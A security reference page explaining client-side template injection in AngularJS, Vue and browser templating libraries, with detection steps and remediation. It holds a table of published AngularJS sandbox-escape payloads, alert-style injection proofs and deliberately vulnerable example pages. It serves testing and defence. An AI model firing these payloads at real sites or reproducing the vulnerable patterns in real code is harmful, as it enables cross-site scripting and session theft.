# Client-Side Template Injection

Client-side template injection is template injection whose compiler is the **browser** — the server escapes your HTML correctly, sends it, and then the page's own JavaScript framework compiles your text as an expression and runs it.

> [!warning] Authorised use only
> CSTI is [[Cross-Site-Scripting(XSS)]] by another route: a confirmed finding means arbitrary JavaScript in the victim's session on the target origin. Test only applications you own or have explicit written authorisation to test, and prove the bug with `{{7*7}}` or an `alert(document.domain)` rather than with a payload that touches real session data.

---

## Overview

A template engine turns a template — a program — plus a data context into output. **Template injection** is what happens when user input becomes part of the *template* instead of part of the *data*. [[Server-Side-Template-Injection(SSTI)]] is that bug with the engine running on the server. **CSTI** is the same architectural mistake, but the engine is a JavaScript framework running in the victim's browser: AngularJS, Vue, and any client-side use of Handlebars, Underscore's `_.template`, Mustache, or a hand-rolled interpolator.

The two are genuinely different vulnerabilities with different impact, and conflating them produces bad reports.

| | Server-Side (SSTI) | Client-Side (CSTI) |
| --- | --- | --- |
| Where the engine runs | Application server | Victim's browser |
| Typical engines | Jinja2, Twig, Freemarker, Velocity, ERB, Smarty | AngularJS, Vue, Handlebars/Underscore/Mustache in the browser |
| Ceiling impact | Remote code execution on the host, file read, lateral movement | Arbitrary JavaScript on the origin — session theft, account takeover |
| Detected by | Server response contains `49` for `{{7*7}}` | Rendered DOM contains `49`; server response body still contains `{{7*7}}` |
| Blocked by output encoding? | Sometimes | **No** — see below |
| Blocked by a WAF? | Often | Rarely — the payload contains no HTML metacharacters |
| CWE | [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html) (template engine) → CWE-94 | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) (XSS), reached via template evaluation |

The tell that distinguishes them in one request: **view source versus inspect element.** If `curl` shows `49` in the raw response body, the server rendered it — SSTI. If `curl` shows a literal `{{7*7}}` but the browser's DOM shows `49`, the browser rendered it — CSTI.

```bash
# Raw response — what the server actually sent
curl -s 'https://target.example/search?q=%7B%7B7*7%7D%7D' | grep -o '{{7\*7}}\|49'
```

---

## Why correct HTML escaping does not stop CSTI

This is the part that surprises reviewers. Consider a textbook-correct PHP handler:

```php
<?php
// This is NOT an HTML-injection bug. The escaping is correct.
$q = $_GET['q'] ?? '';
?>
<!doctype html>
<html ng-app>
<head><meta charset="utf-8"><title>Search</title>
  <script src="/vendor/angular-1.7.9/angular.min.js"></script>
</head>
<body>
  <p>No results for: <?= htmlspecialchars($q, ENT_QUOTES, 'UTF-8') ?></p>
</body>
</html>
```

`htmlspecialchars()` escapes `<`, `>`, `&`, `"`, and `'`. The payload `{{7*7}}` contains **none of those characters**. It passes through the encoder byte-for-byte, arrives in the DOM as inert text — and then AngularJS, which is bootstrapped on `<html ng-app>`, walks the DOM, finds an interpolation expression inside an element it controls, and evaluates it.

```text
Request:  /search?q={{7*7}}
Response: <p>No results for: {{7*7}}</p>      <-- correctly escaped, no HTML injected
Rendered: <p>No results for: 49</p>           <-- the browser's template engine ran it
```

The consequences are practical:

- **Output encoding is not a mitigation.** Neither is `ENT_QUOTES`, nor Twig's `|e`, nor Django's autoescaping.
- **HTML-tag-based WAF signatures miss it.** There is no `<`, no `script`, no `onerror`. Many payloads are pure alphanumerics, dots, and brackets.
- **A "sanitised" rich-text field is still vulnerable.** DOMPurify strips dangerous elements and attributes; it does not strip `{{ }}`, because `{{ }}` is not HTML.
- **The vulnerability lives in the intersection.** The server team says "we escape everything" and is right. The frontend team says "we never call `innerHTML`" and is right. The bug is that escaped server output lands inside a region the client-side compiler owns.

---

## AngularJS (Angular 1.x)

AngularJS is the canonical CSTI target because its interpolation is enabled by default across the entire subtree of whatever element carries `ng-app`.

### The scope requirement

An expression only evaluates if it lands inside AngularJS's compiled region. Three cases matter when testing:

1. **`ng-app` on `<html>` or `<body>`** — the whole page is in scope. Every reflection is a candidate.
2. **`ng-app` on an inner element** — only that subtree evaluates. A reflection in the header may be inert while the same reflection in the main panel fires.
3. **No `ng-app` at all, but AngularJS is loaded** — you may be able to bootstrap it yourself if you can inject a single attribute:

```html
<!-- If you can inject HTML at all, you can create your own scope. -->
<div ng-app>{{constructor.constructor('alert(document.domain)')()}}</div>
```

That third case blurs into ordinary HTML injection, but it is worth knowing: an attribute-only injection point that would otherwise be a dead end becomes RCE-in-the-browser because the attacker supplies the compiler's entry point.

Check which version you are facing before choosing a payload:

```javascript
// In the browser console on the target page:
angular.version.full          // e.g. "1.7.9"
document.querySelector('[ng-app],[data-ng-app],[ng-controller]')
```

### The expression sandbox — history, and why it is not a defence

Between AngularJS 1.2 and 1.5, expressions ran inside an "expression sandbox" that blocked access to `Function`, `constructor`, `window`, and similar. A long public game of cat-and-mouse followed, with researchers publishing escape after escape.

The AngularJS team's own position is unambiguous. From the [AngularJS Developer Guide — Security](https://docs.angularjs.org/guide/security):

> "Each version of AngularJS 1 up to, but not including 1.6, contained an expression sandbox, which reduced the surface area of the vulnerability but never removed it."

and

> "In AngularJS 1.6 we removed this sandbox."

The sandbox was removed **because developers were treating it as a security boundary when it never was one** — its purpose was to catch accidental misuse, and leaving it in place encouraged the false belief that user-controlled templates were survivable. The same guide's rules follow directly: *"Do not mix client and server templates"*, *"Do not use user input to generate templates dynamically"*, and if untrusted content must appear, put it inside a region made inert with `ngNonBindable`.

The practical consequence for a tester: **there is no version of AngularJS 1.x in which CSTI is not exploitable.** Pre-1.2 and 1.6+ take a one-liner; the versions in between take a version-specific escape.

### Payloads by version

The following escapes are published by **PortSwigger Research** in [DOM-based AngularJS sandbox escapes](https://portswigger.net/research/dom-based-angularjs-sandbox-escapes). Each string is the **body of an expression** — wrap it in `{{ ... }}` at the injection point.

| AngularJS version | Expression body |
| --- | --- |
| 1.0.1 – 1.1.5 | `constructor.constructor('alert(1)')()` |
| 1.2.0 – 1.2.18 | `a='constructor';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,'alert(1)')()` |
| 1.2.19 – 1.2.23 | `toString.constructor.prototype.toString=toString.constructor.prototype.call;["a","alert(1)"].sort(toString.constructor);` |
| 1.2.27 – 1.2.29, 1.3.0 – 1.3.20 | `{}.")));alert(1)//";` |
| 1.4.0 – 1.4.5 | `o={};l=o[['__lookupGetter__']];(l=l)('event')().target.defaultView.location='javascript:alert(1)';` |
| 1.4.5 – 1.5.8 | `x={y:''.constructor.prototype};x.y.charAt=[].join;[1]\|orderBy:'x=alert(1)'` |
| ≥ 1.6.0 | `constructor.constructor('alert(1)')()` |

> [!note] Verify the version before firing a payload
> These escapes are tightly coupled to internals that changed between point releases. Read `angular.version.full` first. A payload from the wrong band fails silently and wastes a test window; it does not indicate the target is patched.

### A complete vulnerable page and its proof

```html
<!-- https://target.example/profile.php — VULNERABLE -->
<?php $bio = htmlspecialchars($_GET['bio'] ?? '', ENT_QUOTES, 'UTF-8'); ?>
<!doctype html>
<html ng-app>
<head>
  <meta charset="utf-8">
  <title>Profile</title>
  <script src="https://cdn.example/angular/1.7.9/angular.min.js"></script>
</head>
<body>
  <h1>Profile</h1>
  <!-- Server-side escaping is correct. AngularJS still compiles this text node. -->
  <div class="bio"><?= $bio ?></div>
</body>
</html>
```

```text
Step 1 — confirm evaluation (harmless):
  https://target.example/profile.php?bio={{7*7}}
  Rendered DOM shows: 49        Raw response shows: {{7*7}}

Step 2 — confirm AngularJS and its version:
  console: angular.version.full  ->  "1.7.9"   (>= 1.6.0, no sandbox)

Step 3 — prove impact on the origin:
  https://target.example/profile.php?bio={{constructor.constructor('alert(document.domain)')()}}
```

URL-encoded, that final payload is:

```text
/profile.php?bio=%7B%7Bconstructor.constructor('alert(document.domain)')()%7D%7D
```

Once expression evaluation is confirmed, the impact is full [[Cross-Site-Scripting(XSS)]] — the expression body is arbitrary JavaScript, so anything in [[Generic-XSS-Payloads]] applies from that point on.

### Custom interpolation delimiters

Do not conclude "not vulnerable" because `{{7*7}}` produced nothing. An application can rebind the markers:

```javascript
angular.module('app').config(function ($interpolateProvider) {
  $interpolateProvider.startSymbol('[[').endSymbol(']]');
});
```

`[[` / `]]`, `<%` / `%>`, and `${` / `}` are all seen in the wild, usually to avoid clashing with a server-side engine. Grep the bundle for `startSymbol` and retry with the real delimiters.

### `ng-csp` and CSP

AngularJS supports an `ng-csp` attribute that switches it into a mode compatible with a CSP that forbids `unsafe-eval`. In that mode AngularJS interprets expressions with its own parser rather than generating functions. It changes which payloads work — `constructor.constructor(...)` depends on `Function` construction — but it does not remove the injection: expression evaluation, DOM access, and `location` assignment remain available. Treat CSP as a damage limiter, not a fix; see [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] and [[Content-Security-Policy-Bypass]].

---

## Vue.js

Vue compiles template strings into render functions and evaluates the expressions inside them. The Vue team states the risk plainly in the [Vue Security Guide](https://vuejs.org/guide/best-practices/security.html):

> "The most fundamental security rule when using Vue is **never use non-trusted content as your component template**. Doing so is equivalent to allowing arbitrary JavaScript execution in your application - and worse, could lead to server breaches if the code is executed during server-side rendering."

and, on why Vue does not attempt an AngularJS-style sandbox:

> "Vue templates are compiled into JavaScript, and expressions inside templates will be executed as part of the rendering process. Although the expressions are evaluated against a specific rendering context, due to the complexity of potential global execution environments, it is impractical for a framework like Vue to completely shield you from potential malicious code execution without incurring unrealistic performance overhead."

Note the second half of the first quote: with server-side rendering in the pipeline, a Vue template injection can cross back over into [[Server-Side-Template-Injection(SSTI)]] territory.

### Case A — mounting Vue over server-rendered HTML

The exploitable configuration requires the **runtime + compiler** build of Vue (the full `vue.global.js` / `vue.js`, not the runtime-only bundle that ships with a build step), because only that build compiles DOM or string templates at run time.

```html
<!-- https://target.example/page.php — VULNERABLE -->
<?php $note = htmlspecialchars($_GET['note'] ?? '', ENT_QUOTES, 'UTF-8'); ?>
<!doctype html>
<html>
<head>
  <meta charset="utf-8"><title>Notes</title>
  <!-- full build: includes the template compiler -->
  <script src="https://unpkg.com/vue@3/dist/vue.global.js"></script>
</head>
<body>
  <div id="app">
    <p>Your note: <?= $note ?></p>
  </div>
  <script>
    // Vue compiles the EXISTING DOM of #app as its template.
    Vue.createApp({ data() { return { user: 'alice' }; } }).mount('#app');
  </script>
</body>
</html>
```

```text
/page.php?note={{7*7}}                                  ->  renders 49
/page.php?note={{constructor.constructor('alert(1)')()}} ->  alert on the target origin
```

Vue 3 evaluates expressions against the component's render context. `constructor.constructor` resolves through the context object's prototype chain to `Function`, which is why the AngularJS 1.6+ payload transfers directly. There is no sandbox to escape — by design, per the quote above.

### Case B — a user-supplied string used as a template

```javascript
// NEVER DO THIS — straight out of the Vue security guide.
Vue.createApp({
  template: `<div>` + userProvidedString + `</div>`
}).mount('#app');
```

### Case C — `v-html`

`v-html` is not template injection; it is a direct HTML sink, equivalent to `innerHTML`. Vue's guide allows it *"in cases where you know the HTML is safe"* while warning that *"User-provided HTML can never be considered 100% safe unless it's in a sandboxed iframe or in a part of the app where only the user who wrote that HTML can ever be exposed to it."* Content inserted by `v-html` is **not** compiled as a Vue template, so `{{ }}` inside it is inert — but ordinary XSS payloads are not. Treat it under [[DOM-Based-Cross-Site-Scripting]], not here.

### Angular 2+ is a different story

Modern Angular (2 and later) is normally compiled ahead of time; component templates are turned into JavaScript at build time and there is no runtime string compiler in the shipped bundle. Interpolation in server-rendered HTML that Angular did not compile is simply inert text. CSTI resurfaces only where an application deliberately reintroduces runtime compilation — a JIT build combined with dynamically constructed component templates. Do not assume Angular 2+ is exploitable because AngularJS was; confirm that a runtime compiler is present.

---

## Other client-side engines

Any templating library used **in the browser** with an attacker-influenced template string is CSTI.

```javascript
// Underscore / Lodash — _.template compiles to a function via `new Function`.
// VULNERABLE: the user's text becomes template SOURCE.
const render = _.template('<li>' + userInput + '</li>');
document.getElementById('list').innerHTML = render({ name: 'alice' });
```

```text
userInput = <%= constructor.constructor('alert(1)')() %>      // Underscore default delimiters
```

```javascript
// Handlebars in the browser — same shape.
const tpl = Handlebars.compile('<div>' + userInput + '</div>');
```

Handlebars is logic-less and its expressions cannot reach `Function` directly, so a raw `{{7*7}}` will not evaluate arithmetic — but `{{{userControlled}}}` (triple-stache) disables escaping and is a plain HTML sink, and a user-controlled *template* can reference any helper the application registered. Audit the registered helpers before declaring it safe.

A useful discriminator when you see `{{7*7}}` reflected verbatim:

| Rendered result | Likely engine |
| --- | --- |
| `49` | AngularJS, Vue, or a JS engine that evaluates arithmetic |
| `{{7*7}}` unchanged in the DOM | Handlebars/Mustache (no arithmetic), or no engine at all |
| `49` in the **raw HTTP response** | Server-side — pivot to [[Detecting-SSTI]] |

---

## Impact

| Scenario | What the attacker gains | Typical severity |
| --- | --- | --- |
| Reflected CSTI in an AngularJS page (`ng-app` on `<html>`) | Reflected XSS on the origin, one crafted link away | High |
| Stored CSTI (profile bio, comment, filename) rendered in a template region | Stored XSS hitting every viewer, including administrators | Critical |
| CSTI in a page that also holds a session cookie without `HttpOnly` | Direct session theft | Critical |
| CSTI reachable in an admin panel | Privilege escalation via forced administrative actions | Critical |
| CSTI in a Vue app with server-side rendering | Potential escalation to server-side code execution — verify | Critical |
| CSTI behind a strict CSP with no `unsafe-eval` | DOM read/write and data exfiltration, but constrained code paths | Medium–High |
| CSTI in a page with no sensitive state and a strict CSP | Limited — still report; the sink is real | Low–Medium |

CSTI's rating should not be discounted for being "client-side". Escaping is already in place and already working; the failure is architectural, so the usual remediation the client expects to apply — "escape the output" — will not fix it.

---

## Detection

**1 — Fingerprint the client-side engine first.** Which payload to send depends entirely on this.

```bash
curl -s https://target.example/ \
  | grep -oE '(angular|vue|handlebars|mustache|underscore|lodash)[-.a-z0-9]*\.(min\.)?js'
```

```javascript
// In the browser console:
window.angular   && angular.version.full          // AngularJS
window.Vue       && Vue.version                   // Vue
window.Handlebars&& Handlebars.VERSION
document.querySelector('[ng-app],[data-ng-app],[ng-controller],[v-if],[v-for],[data-v-app],#app')
```

**2 — Send a non-destructive polyglot at every reflection point.** Arithmetic proves *evaluation*, which is what separates CSTI from plain reflection:

```text
{{7*7}}          [[7*7]]          <%= 7*7 %>          ${7*7}          {{7*'7'}}
```

`{{7*'7'}}` is a useful second probe: JavaScript coerces the string, so it also returns `49`, while several server-side engines error instead — a cheap engine discriminator.

**3 — Compare raw response against rendered DOM.** This is the single most important step and the one that classifies the finding correctly:

```bash
# Raw bytes from the server
curl -s 'https://target.example/search?q=%7B%7B7*7%7D%7D' -o /tmp/raw.html
grep -c '{{7\*7}}' /tmp/raw.html     # 1 => server did NOT evaluate
grep -c '49'      /tmp/raw.html      # 0 => confirms client-side if the DOM shows 49
```

Then load the same URL in a browser and read the *rendered* DOM (Inspect Element, not View Source). `49` in the DOM with `{{7*7}}` in the raw body is CSTI, confirmed.

**4 — Automate the DOM comparison** where a headless browser is available. `node` is present in this environment (`/usr/bin/node`); a Playwright or Puppeteer script that fetches the raw body, renders the page, and diffs the two makes this repeatable across a large URL list. If neither library is installed, the manual curl-plus-inspect procedure above is sufficient and has no dependencies.

**5 — Test outside the obvious reflection points.** CSTI fires anywhere inside the compiled subtree:

- Query parameters, path segments, and `Referer`-derived breadcrumbs.
- Stored fields: display name, bio, comment body, uploaded filename, organisation name.
- Error and "no results found" strings — these echo input and are frequently missed by the frontend review.
- Attribute values inside the Angular subtree, including `title` and `alt`.

**6 — Check for custom delimiters before writing it off.**

```bash
grep -rnE "startSymbol|endSymbol|interpolate\s*[:=]|delimiters\s*[:=]" \
  --include='*.js' --include='*.ts' .
```

**7 — Code review.** Search for the architectural mistake directly:

```bash
# Client-side template built from a variable rather than a literal
grep -rnE "\.template\s*\(|Handlebars\.compile\s*\(|_\.template\s*\(|\$compile\s*\(|\$eval\s*\(" \
  --include='*.js' --include='*.ts' --include='*.php' .

# Vue full build (has the runtime compiler) — a prerequisite for Case A
grep -rn "vue.global.js\|vue.js\"\|runtimeCompiler" --include='*.html' --include='*.js' .
```

**Review checklist:**

- [ ] No server-rendered user data appears inside an element governed by `ng-app` / a Vue mount root.
- [ ] No client-side template is built by concatenation with a variable.
- [ ] `$compile`, `$eval`, `_.template`, and `Handlebars.compile` are never called on user-influenced strings.
- [ ] AngularJS version is recorded in the report — every 1.x version is exploitable.
- [ ] Custom interpolation delimiters have been enumerated and tested.

---

## Remediation

**The fix is architectural: never let server-rendered user content land inside a client-side template region.** Encoding is already correct in these applications and does not help.

**1 — Do not mix client and server templates.** This is the AngularJS guide's own first rule. Deliver user data to the client as *data*, not as pre-rendered markup:

```php
<?php
// The server emits JSON; the value is never part of a template region.
$bio = $_GET['bio'] ?? '';
?>
<div id="app" data-bio="<?= htmlspecialchars(json_encode($bio, JSON_HEX_TAG|JSON_HEX_AMP|JSON_HEX_APOS|JSON_HEX_QUOT), ENT_QUOTES, 'UTF-8') ?>"></div>
```

```javascript
// The client binds it as a value. {{ }} inside a bound value is never compiled.
const bio = JSON.parse(document.getElementById('app').dataset.bio);
Vue.createApp({ data: () => ({ bio }) }).mount('#app');
// Template: <p>Your note: {{ bio }}</p>   -- bio is DATA, not template source
```

Interpolated *values* are inert. Only the template itself is compiled. That is the whole distinction, and getting it right removes the bug class.

**2 — If untrusted content must be placed in the DOM directly, make the region inert.**

```html
<!-- AngularJS: the compiler skips this subtree entirely. -->
<div ng-non-bindable><?= htmlspecialchars($bio, ENT_QUOTES, 'UTF-8') ?></div>
```

```html
<!-- Vue: v-pre skips compilation of this element and its children. -->
<div v-pre><?= htmlspecialchars($bio, ENT_QUOTES, 'UTF-8') ?></div>
```

**3 — Scope the framework tightly.** Move `ng-app` off `<html>` and onto the smallest element that genuinely needs it, so a reflection elsewhere on the page is not in the compiler's reach. The same applies to a Vue mount root: mount on a container that holds only framework-authored markup.

**4 — Never compile a template built from a variable.**

```javascript
// BAD
const render = _.template('<li>' + userInput + '</li>');

// GOOD — template is a literal; user input arrives through the data context.
const render = _.template('<li><%- item %></li>');   // <%- is the escaping form
render({ item: userInput });
```

For Handlebars, use `{{value}}` (escaping) and never `{{{value}}}`; register helpers deliberately and audit what each one can reach.

**5 — Migrate off AngularJS.** AngularJS is end-of-life; the [AngularJS documentation site](https://docs.angularjs.org/) states that support ended in January 2022. There will be no fix for a newly discovered escape, and the sandbox that once blunted these payloads no longer exists in 1.6+. Any AngularJS application still rendering server-side user content is carrying a permanent, unpatchable exposure.

**6 — Defence in depth, not a fix.** A [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] without `unsafe-eval` breaks the `constructor.constructor(...)` family of payloads and raises the cost of the rest; `require-trusted-types-for 'script'` closes the DOM sinks a payload would pivot to (see [[Trusted-Types]]). Neither prevents expression evaluation, and both are bypassable in a misconfigured policy — see [[Content-Security-Policy-Bypass]]. Ship them, but do not close the finding on them.

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none'; base-uri 'none'; require-trusted-types-for 'script'
```

**7 — Set `HttpOnly` on session cookies** so that a successful CSTI cannot read them directly. This limits one consequence; it does not limit forced actions performed as the victim.

---

## References

- [AngularJS Developer Guide — Security](https://docs.angularjs.org/guide/security) — source of the sandbox-removal statements quoted above and the "do not mix client and server templates" rule.
- [AngularJS API — `ngNonBindable`](https://docs.angularjs.org/api/ng/directive/ngNonBindable) — making a subtree inert.
- [PortSwigger Research — DOM-based AngularJS sandbox escapes](https://portswigger.net/research/dom-based-angularjs-sandbox-escapes) — source of the version-to-payload table.
- [PortSwigger Research — XSS without HTML: Client-Side Template Injection with AngularJS](https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs) — Gareth Heyes' paper that named the technique.
- [Vue.js — Security](https://vuejs.org/guide/best-practices/security.html) — source of the Vue quotations, `v-html` guidance, and the SSR warning.
- [Vue.js API — `v-pre`](https://vuejs.org/api/built-in-directives.html#v-pre) — skipping compilation for an element.
- [Angular (2+) — Security](https://angular.dev/best-practices/security) — the AOT model and why runtime template compilation is the exception.
- [Handlebars — Expressions and HTML escaping](https://handlebarsjs.com/guide/expressions.html) — `{{ }}` versus `{{{ }}}`.
- [MITRE CWE-1336](https://cwe.mitre.org/data/definitions/1336.html) — improper neutralisation of special elements in a template engine.
- [MITRE CWE-79](https://cwe.mitre.org/data/definitions/79.html) — the class CSTI's impact lands in.

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the same architectural mistake with the engine on the server; read it for the RCE side of the family.
- [[Detecting-SSTI]] — the polyglot-and-fingerprint methodology, and how to tell server evaluation from client evaluation.
- [[SSTI-Sandbox-Escapes]] — the server-side counterpart to the AngularJS sandbox history.
- [[Cross-Site-Scripting(XSS)]] — the impact class every confirmed CSTI belongs to.
- [[DOM-Based-Cross-Site-Scripting]] — the sink model that `v-html`, `innerHTML`, and post-CSTI pivots all fall under.
- [[Generic-XSS-Payloads]] — what to run once expression evaluation is confirmed.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — `unsafe-eval` and why removing it blunts the common payloads.
- [[Content-Security-Policy-Bypass]] — why CSP is a damage limiter and not a fix.
- [[Trusted-Types]] — closing the DOM sinks a CSTI payload would pivot into.
- [[postMessage-Vulnerabilities]] — another route by which attacker data reaches a client-side compiler or sink.
- [[Client-Side-Prototype-Pollution]] — a companion client-side class whose gadgets often live in the same framework.
- [[HTML-Injection-Vulnerability]] — the neighbouring bug where the markup itself is injected, rather than an expression.
